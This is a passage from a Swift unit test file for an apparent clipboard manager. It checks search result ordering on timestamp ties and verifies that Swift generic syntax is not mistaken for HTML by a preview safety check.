        var tieB = ClipboardItem(copiedAt: r15T, source: .init(), kind: .text, textPreview: "beta", payloadByteCount: 20, fingerprint: "fp-tb")
        tieB.occurrenceRevision = 1
        let filterRanked = SearchEngine.search(
            query: "type:text",
            items: [tieA, tieB],
            stacks: [],
            lastUserCopyID: tieA.id
        )
        XCTAssertEqual(filterRanked.map(\.id), [tieA.id, tieB.id], "L2: Non-empty filter-only search must honor lastUserCopyID on equal-tier timestamp ties")
        let filterRankedNoLast = SearchEngine.search(
            query: "type:text",
            items: [tieA, tieB],
            stacks: [],
            lastUserCopyID: nil
        )
        XCTAssertEqual(filterRankedNoLast.map(\.id), [tieB.id, tieA.id], "L2: Without lastUserCopyID, higher array offset (later insertion) must win equal-tier timestamp ties")

        // Codex R15 L4: Repeated Swift generics (`<A>`, `<P>`, `<T>`) MUST NOT be classified as HTML!
        let swiftGenericA = "func f<A>(_ xs: Array<A>) {}"
        XCTAssertFalse(SafeHTMLPreview.looksLikeHTML(swiftGenericA), "L4: Repeated Swift generic <A> must NOT be detected as HTML")
        XCTAssertEqual(CodeHighlighter.detectLanguage(for: swiftGenericA), .swift, "L4: Swift generic declaration must detect as Swift, not HTML")
        XCTAssertTrue(CodeHighlighter.markdownCodeBlock(for: swiftGenericA).hasPrefix("```swift\n"))

        let swiftGenericP = "let x: Box<P> = Box<P>()"
        XCTAssertFalse(SafeHTMLPreview.looksLikeHTML(swiftGenericP), "L4: Repeated generic <P> must NOT be detected as HTML")

        let swiftGenericT = "struct Holder<T> { var values: Array<T>; var backup: Optional<T> }"
        XCTAssertFalse(SafeHTMLPreview.looksLikeHTML(swiftGenericT), "L4: Repeated generic <T> must NOT be detected as HTML")

        // Real HTML glued onto text WITH closing tag or attributes STILL detects as HTML!
        XCTAssertTrue(SafeHTMLPreview.looksLikeHTML("line1<p>line2</p>"))
        XCTAssertTrue(SafeHTMLPreview.looksLikeHTML("click<a href=\"https://example.com\">here</a>"))
        XCTAssertTrue(SafeHTMLPreview.looksLikeHTML("line1<br>line2<br>"))
    }
}
